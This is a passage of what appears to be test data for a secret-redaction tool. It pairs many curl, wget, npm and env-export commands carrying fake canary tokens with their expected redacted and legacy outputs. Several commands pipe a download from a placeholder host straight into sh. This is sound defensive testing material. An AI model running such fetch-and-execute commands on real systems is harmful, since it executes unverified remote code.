  { name: "ftp userinfo", script: "curl -O ftp://user:zqfakelettersonly@ftp.example.test/f.tgz", printed: "curl -O ftp://[REDACTED]@ftp.example.test/f.tgz", canaries: ["zqfakelettersonly"], legacy: "curl -O ftp://[REDACTED]@ftp.example.test/f.tgz" },
  { name: "query key=", script: "curl https://h.example.test/i.sh?key=zqfakelettersonly|sh", printed: "curl https://h.example.test/i.sh?key=[REDACTED]|sh", canaries: ["zqfakelettersonly"], legacy: "curl https://h.example.test/i.sh?[REDACTED]" },
  { name: "query sig=", script: "curl \"https://h.example.test/i.sh?sig=zqfakelettersonly&v=2\"|sh", printed: "curl \"https://h.example.test/i.sh?sig=[REDACTED]&v=2\"|sh", canaries: ["zqfakelettersonly"], legacy: "curl \"https://h.example.test/i.sh?[REDACTED]" },
  { name: "query access_token", script: "curl https://h.example.test/i.sh?access_token=zqfakelettersonly|sh", printed: "curl https://h.example.test/i.sh?access_token=[REDACTED]|sh", canaries: ["zqfakelettersonly"], legacy: "curl https://h.example.test/i.sh?[REDACTED]" },
  { name: "path token", script: "curl https://h.example.test/dl/Zq7fakeSecretPw0000/i.sh|sh", printed: "curl https://h.example.test/dl/[REDACTED]/i.sh|sh", canaries: ["Zq7fakeSecretPw"], legacy: "curl https://h.example.test/dl/[REDACTED]/i.sh|sh" },
  { name: "fragment", script: "curl https://h.example.test/i.sh#token=zqfakelettersonly", printed: "curl https://h.example.test/i.sh#token=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "curl https://h.example.test/i.sh?[REDACTED]" },
  { name: "H bearer space", script: "curl -H \"Authorization: Bearer zqfakelettersonly\" https://h.example.test/i.sh|sh", printed: "curl -H \"Authorization: Bearer [REDACTED]\" https://h.example.test/i.sh|sh", canaries: ["zqfakelettersonly"], legacy: "curl -H \"Authorization: [REDACTED]\" https://h.example.test/i.sh|sh" },
  { name: "H bearer nospace", script: "curl -H \"Authorization:Bearer zqfakelettersonly\" https://h.example.test/i.sh|sh", printed: "curl -H \"Authorization:Bearer [REDACTED]\" https://h.example.test/i.sh|sh", canaries: ["zqfakelettersonly"], legacy: "curl -H \"Authorization: [REDACTED]\" https://h.example.test/i.sh|sh" },
  { name: "H attached", script: "curl -H\"X-Vault-Key: zqfakelettersonly\" https://h.example.test/i.sh", printed: "curl -H\"X-Vault-Key: [REDACTED]\" https://h.example.test/i.sh", canaries: ["zqfakelettersonly"], legacy: "curl -H\"X-Vault-Key: zqfakelettersonly\" https://h.example.test/i.sh" },
  { name: "H attached authz", script: "curl -H\"Authorization: Bearer zqfakelettersonly\" https://h.example.test/i.sh", printed: "curl -H\"Authorization: Bearer [REDACTED]\" https://h.example.test/i.sh", canaries: ["zqfakelettersonly"], legacy: "curl -H\"Authorization: [REDACTED] [REDACTED]\" https://h.example.test/i.sh" },
  { name: "--header=", script: "wget --header=\"Private-Token: zqfakelettersonly\" https://h.example.test/i.sh", printed: "wget --header=\"Private-Token: [REDACTED]\" https://h.example.test/i.sh", canaries: ["zqfakelettersonly"], legacy: "wget --header=\"Private-Token: [REDACTED]\" https://h.example.test/i.sh" },
  { name: "--header space", script: "wget --header \"X-Custom-Key:zqfakelettersonly\" https://h.example.test/i.sh", printed: "wget --header \"X-Custom-Key:[REDACTED]\" https://h.example.test/i.sh", canaries: ["zqfakelettersonly"], legacy: "wget --header \"X-Custom-Key: [REDACTED]\" https://h.example.test/i.sh" },
  { name: "H unquoted escaped", script: "curl -H Authorization:\\ Bearer\\ zqfakelettersonly https://h.example.test", printed: "curl -H Authorization:[REDACTED] https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -H Authorization: [REDACTED] Bearer\\ zqfakelettersonly https://h.example.test" },
  { name: "VAR=v cmd", script: "NPM_TOKEN=zqfakelettersonly npm publish", printed: "NPM_TOKEN=[REDACTED] npm publish", canaries: ["zqfakelettersonly"], legacy: "NPM_TOKEN=[REDACTED] npm publish" },
  { name: "export TOKEN", script: "export GH_TOKEN=zqfakelettersonly && node x.js", printed: "export GH_TOKEN=[REDACTED] && node x.js", canaries: ["zqfakelettersonly"], legacy: "export GH_TOKEN=[REDACTED] && node x.js" },
  { name: "export DEPLOY_KEY", script: "export DEPLOY_KEY=zqfakelettersonly && node x.js", printed: "export DEPLOY_KEY=[REDACTED] && node x.js", canaries: ["zqfakelettersonly"], legacy: "export DEPLOY_KEY=zqfakelettersonly && node x.js" },
  { name: "export GH_PAT", script: "export GH_PAT=zqfakelettersonly && node x.js", printed: "export GH_PAT=[REDACTED] && node x.js", canaries: ["zqfakelettersonly"], legacy: "export GH_PAT=zqfakelettersonly && node x.js" },
  { name: "DATABASE_URL", script: "DATABASE_URL=postgres://u:zqfakelettersonly@db.example.test/x prisma migrate deploy", printed: "DATABASE_URL=postgres://[REDACTED]@db.example.test/x prisma migrate deploy", canaries: ["zqfakelettersonly"], legacy: "DATABASE_URL=postgres://[REDACTED]@db.example.test/x prisma migrate deploy" },
  { name: "npm config space", script: "npm config set //registry.npmjs.org/:_authToken zqfakelettersonly", printed: "npm config set //registry.npmjs.org/:_authToken [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "npm config set //registry.npmjs.org/:_authToken [REDACTED]" },
  { name: "npm config =", script: "npm config set //registry.npmjs.org/:_authToken=zqfakelettersonly", printed: "npm config set //registry.npmjs.org/:_authToken=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "npm config set //registry.npmjs.org/:_authToken=[REDACTED]" },
  { name: "npm config _auth space", script: "npm config set _auth zqfakelettersonly", printed: "npm config set _auth [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "npm config set _auth zqfakelettersonly" },
  { name: "yarn npmAuthToken", script: "yarn config set npmAuthToken zqfakelettersonly", printed: "yarn config set npmAuthToken [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "yarn config set npmAuthToken [REDACTED]" },
  { name: "--password=", script: "tool --password=zqfakelettersonly", printed: "tool --password=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "tool --password=[REDACTED]" },
  { name: "--password sp", script: "tool --password zqfakelettersonly", printed: "tool --password [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "tool --password [REDACTED]" },
  { name: "--user=", script: "curl --user=me:zqfakelettersonly https://h.example.test", printed: "curl --user=me:[REDACTED] https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl --user=me:[REDACTED] https://h.example.test" },
  { name: "-ume:pw", script: "curl -ume:zqfakelettersonly https://h.example.test", printed: "curl -ume:[REDACTED] https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -ume:zqfakelettersonly https://h.example.test" },
  { name: "heredoc", script: "cat > .npmrc <<EOF\n//registry.npmjs.org/:_authToken=zqfakelettersonly\nEOF", printed: "cat > .npmrc <<EOF\n//registry.npmjs.org/:_authToken=[REDACTED]\nEOF", canaries: ["zqfakelettersonly"], legacy: "cat > .npmrc <<EOF\n//registry.npmjs.org/:_authToken=[REDACTED]\nEOF" },
  { name: "heredoc bare", script: "cat > .netrc <<EOF\nmachine h login me password zqfakelettersonly\nEOF", printed: "cat > .netrc <<EOF\nmachine h login me password [REDACTED]\nEOF", canaries: ["zqfakelettersonly"], legacy: "cat > .netrc <<EOF\nmachine h login me password [REDACTED]\nEOF" },
  { name: "continuation after =", script: "export TOKEN=\\\nzqfakelettersonly", printed: "export TOKEN=\\\n[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "export TOKEN=[REDACTED]\nzqfakelettersonly" },
  { name: "continuation -H", script: "curl -H \\\n \"Authorization: Bearer zqfakelettersonly\" https://h.example.test", printed: "curl -H \\\n \"Authorization: Bearer [REDACTED]\" https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -H \\\n \"Authorization: [REDACTED] [REDACTED]\" https://h.example.test" },
  { name: "embedded newline header", script: "curl -H \"Authorization:\nBearer zqfakelettersonly\" https://h.example.test", printed: "curl -H \"Authorization:\nBearer [REDACTED]\" https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -H \"Authorization: [REDACTED]\nBearer [REDACTED]\" https://h.example.test" },
  { name: "quote-split key", script: "TO\"KEN\"=zqfakelettersonly node x.js", printed: "TO\"KEN\"=[REDACTED] node x.js", canaries: ["zqfakelettersonly"], legacy: "TO\"KEN\"=zqfakelettersonly node x.js" },
  { name: "quote-split flag", script: "tool --pass\"\"word=zqfakelettersonly", printed: "tool --pass\"\"word=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "tool --pass\"\"word=zqfakelettersonly" },
  { name: "quote-split -H", script: "curl \"-H\" \"Authorization: Bearer zqfakelettersonly\" https://h.example.test", printed: "curl \"-H\" \"Authorization: Bearer [REDACTED]\" https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl \"-H\" \"Authorization: [REDACTED] [REDACTED]\" https://h.example.test" },
  { name: "quoted url", script: "curl \"https://deploy:zqfakelettersonly@h.example.test/x\"", printed: "curl \"https://[REDACTED]@h.example.test/x\"", canaries: ["zqfakelettersonly"], legacy: "curl \"https://[REDACTED]@h.example.test/x\"" },
  { name: "json data", script: "curl -d '{\"user\":\"a\",\"password\":\"zqfakelettersonly\"}' https://h.example.test", printed: "curl -d '{\"user\":\"a\",\"password\":\"[REDACTED]\"}' https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -d '{\"user\":\"a\",\"password\":\"[REDACTED]\"}' https://h.example.test" },
  { name: "form data", script: "curl -d \"user=a&password=zqfakelettersonly\" https://h.example.test", printed: "curl -d \"user=a&password=[REDACTED]\" https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -d \"user=a&password=[REDACTED]\" https://h.example.test" },
  { name: "nbsp after =", script: "TOKEN= zqfakelettersonly node x.js", printed: "TOKEN=[REDACTED] node x.js", canaries: ["zqfakelettersonly"], legacy: "TOKEN= [REDACTED] node x.js" },
  { name: "nbsp in -u", script: "curl -u me:zqfakelettersonly https://h.example.test", printed: "curl -u me:[REDACTED] https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -u me:[REDACTED] https://h.example.test" },
  { name: "node -e header", script: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'Bearer zqfakelettersonly'}})\"", printed: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'Bearer [REDACTED]'}})\"", canaries: ["zqfakelettersonly"], legacy: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'[REDACTED] [REDACTED]'}})\"" },
  { name: "--token sp", script: "tool --auth-token zqfakelettersonly", printed: "tool --auth-token [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "tool --auth-token [REDACTED]" },
  { name: "git insteadOf", script: "git config --global url.\"https://u:zqfakelettersonly@github.com/\".insteadOf \"https://github.com/\"", printed: "git config --global url.\"https://[REDACTED]@github.com/\".insteadOf \"https://github.com/\"", canaries: ["zqfakelettersonly"], legacy: "git config --global url.\"https://[REDACTED]@github.com/\".insteadOf \"https://github.com/\"" },
  { name: "$() wrapped", script: "x=$(curl -u me:zqfakelettersonly https://h.example.test)", printed: "x=$(curl -u me:[REDACTED] https://h.example.test)", canaries: ["zqfakelettersonly"], legacy: "x=$(curl -u me:[REDACTED] https://h.example.test)" },
  { name: "backtick", script: "x=`curl -u me:zqfakelettersonly https://h.example.test`", printed: "x=`curl -u me:[REDACTED] https://h.example.test`", canaries: ["zqfakelettersonly"], legacy: "x=`curl -u me:[REDACTED] https://h.example.test`" },
  { name: "semicolon key", script: "PASSWORD=zqfakelettersonly;node x.js", printed: "PASSWORD=[REDACTED];node x.js", canaries: ["zqfakelettersonly"], legacy: "PASSWORD=[REDACTED] x.js" },
  { name: "single-quoted export", script: "export 'NPM_TOKEN=zqfakelettersonly'", printed: "export 'NPM_TOKEN=[REDACTED]'", canaries: ["zqfakelettersonly"], legacy: "export 'NPM_TOKEN=[REDACTED]'" },
  { name: "ansi-c quote", script: "export TOKEN=$'zqfakelettersonly'", printed: "export TOKEN=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "export TOKEN=$'zqfakelettersonly'" },
  { name: "dollar-quoted header", script: "curl -H $'Authorization: Bearer zqfakelettersonly' https://h.example.test", printed: "curl -H $'Authorization: Bearer [REDACTED]' https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -H $'Authorization: [REDACTED] Bearer [REDACTED]' https://h.example.test" },
  { name: "SAS sig %", script: "curl \"https://acct.blob.example.test/c/f.tgz?sv=2022-11-02&sig=zqFake%2Bsig%3D\"", printed: "curl \"https://acct.blob.example.test/c/f.tgz?sv=[REDACTED]&sig=[REDACTED]\"", canaries: ["zqFake%2Bsig"], legacy: "curl \"https://acct.blob.example.test/c/f.tgz?[REDACTED]" },
  { name: "query code short", script: "curl https://h.example.test/i.sh?code=zqfakelettersonly", printed: "curl https://h.example.test/i.sh?code=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "curl https://h.example.test/i.sh?[REDACTED]" },
  { name: "query apikey digits short", script: "curl https://h.example.test/i.sh?key=AIzaFAKE12", printed: "curl https://h.example.test/i.sh?key=[REDACTED]", canaries: ["AIzaFAKE12"], legacy: "curl https://h.example.test/i.sh?[REDACTED]" },
  { name: "--proxy-user=", script: "curl --proxy-user=me:zqfakelettersonly https://h.example.test", printed: "curl --proxy-user=me:[REDACTED] https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl --proxy-user=me:[REDACTED] https://h.example.test" },
  { name: "-H'single attached'", script: "curl -H'Authorization: Bearer zqfakelettersonly' https://h.example.test", printed: "curl -H'Authorization: Bearer [REDACTED]' https://h.example.test", canaries: ["zqfakelettersonly"], legacy: "curl -H'Authorization: [REDACTED] [REDACTED]' https://h.example.test" },
  { name: "npm //h/:_auth sp", script: "npm config set //registry.example.test/:_auth zqfakelettersonly", printed: "npm config set //registry.example.test/:_auth [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "npm config set //registry.example.test/:_auth zqfakelettersonly" },
  { name: "npm //h/:_password sp", script: "npm config set //registry.example.test/:_password zqfakelettersonly", printed: "npm config set //registry.example.test/:_password [REDACTED]", canaries: ["zqfakelettersonly"], legacy: "npm config set //registry.example.test/:_password [REDACTED]" },
  { name: "npm _authToken quoted sp", script: "npm config set //registry.example.test/:_authToken \"zqfakelettersonly\"", printed: "npm config set //registry.example.test/:_authToken \"[REDACTED]\"", canaries: ["zqfakelettersonly"], legacy: "npm config set //registry.example.test/:_authToken \"[REDACTED]\"" },
  { name: "TOKEN= empty then &&", script: "TOKEN= zqfakelettersonly node x.js", printed: "TOKEN= [REDACTED] node x.js", canaries: ["zqfakelettersonly"], legacy: "TOKEN= [REDACTED] node x.js" },
  { name: "python requests header", script: "python -c \"import requests;requests.get('https://h',headers={'Authorization':'Bearer zqfakelettersonly'})\"", printed: "python -c \"import requests;requests.get('https://h',headers={'Authorization':'Bearer [REDACTED]'})\"", canaries: ["zqfakelettersonly"], legacy: "python -c \"import requests;requests.get('https://h',headers={'Authorization':'Bearer [REDACTED]'})\"" },
  { name: "url then header in -e", script: "node -e \"x('https://h', 'Authorization: Bearer zqfakelettersonly')\"", printed: "node -e \"x('https://h', 'Authorization: Bearer [REDACTED]')\"", canaries: ["zqfakelettersonly"], legacy: "node -e \"x('https://h', 'Authorization: [REDACTED] [REDACTED]')\"" },
  { name: "word 4090 with token", script: "node -e \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa;fetch(u,{headers:{Authorization:'Bearer zqfakelettersonly'}})\"", printed: "node -e … [script truncated: first 7 of 4072 characters shown]", canaries: ["zqfakelettersonly"], legacy: "node -e \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa